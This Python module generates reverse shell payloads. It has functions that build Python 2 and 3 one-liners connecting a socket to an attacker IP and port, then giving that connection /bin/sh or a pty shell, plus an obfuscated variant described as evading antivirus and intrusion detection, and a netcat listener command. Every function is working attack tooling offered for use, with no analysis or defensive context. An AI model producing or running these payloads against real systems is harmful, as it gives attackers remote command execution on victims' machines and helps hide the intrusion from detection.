"""
Python 2 and Python 3 reverse shell generators.
Author: Muhammad Shaban
"""


def _generate_python(ip: str, port: int, version: int) -> str:
    """Generate standard Python reverse shell payload."""
    return (
        f"python{version} -c 'import socket,subprocess,os;"
        f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        f"s.connect((\"{ip}\",{port}));"
        f"os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); "
        f"os.dup2(s.fileno(),2);"
        f"p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
    )


def _generate_python_pty(ip: str, port: int, version: int) -> str:
    """Generate Python reverse shell using pty for TTY."""
    return (
        f"python{version} -c 'import socket,os,pty;"
        f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        f"s.connect((\"{ip}\",{port}));"
        f"os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); "
        f"os.dup2(s.fileno(),2);"
        f"pty.spawn(\"/bin/sh\")'"
    )


def _generate_python_obfuscated(ip: str, port: int, version: int,
                                 var_name: str = 'a') -> str:
    """Generate obfuscated Python reverse shell using __import__()."""
    b = chr(ord(var_name) + 1)
    c = chr(ord(var_name) + 2)
    return (
        f"python{version} -c '"
        f"{var_name}=__import__;"
        f"{b}={var_name}(\"socket\");"
        f"{c}={var_name}(\"subprocess\").call;"
        f"o={var_name}(\"os\").dup2;"
        f"s={b}.socket({b}.AF_INET,{b}.SOCK_STREAM);"
        f"s.connect((\"{ip}\",{port}));"
        f"f=s.fileno;o(f(),0);o(f(),1);o(f(),2);"
        f"{c}([\"/bin/sh\",\"-i\"]);'"
    )


def generate(ip: str, port: int, obfuscate: bool = False) -> dict:
    """Generate Python 2 and Python 3 reverse shell payloads.

    Args:
        ip: Attacker IP address
        port: Listener port
        obfuscate: If True, replaces direct imports with __import__() calls
                   using single-letter variable names for basic AV/IDS evasion.

    Returns:
        dict: Mapping of variant names to payload strings
    """
    results = {}

    if obfuscate:
        results["python2"] = _generate_python_obfuscated(ip, port, 2, 'x')
        results["python3"] = _generate_python_obfuscated(ip, port, 3, 'y')
    else:
        results["python2"] = _generate_python(ip, port, 2)
        results["python3"] = _generate_python(ip, port, 3)

    results["python2_pty"] = _generate_python_pty(ip, port, 2)
    results["python3_pty"] = _generate_python_pty(ip, port, 3)

    return results


def get_listener() -> str:
    """Get the listener command for Python shells."""
    return "nc -lvnp {port}"